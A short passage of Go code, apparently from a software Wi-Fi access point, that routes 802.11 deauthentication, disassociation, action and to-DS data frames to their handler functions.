	case layers.Dot11TypeMgmtDeauthentication, layers.Dot11TypeMgmtDisassociation:
		ap.handleTeardown(dot11)
	case layers.Dot11TypeMgmtAction:
		ap.handleAction(pkt, dot11)
	default:
		if dot11.Type.MainType() == layers.Dot11TypeData && dot11.Flags.ToDS() {
			ap.handleData(pkt, dot11)
		}
	}
}
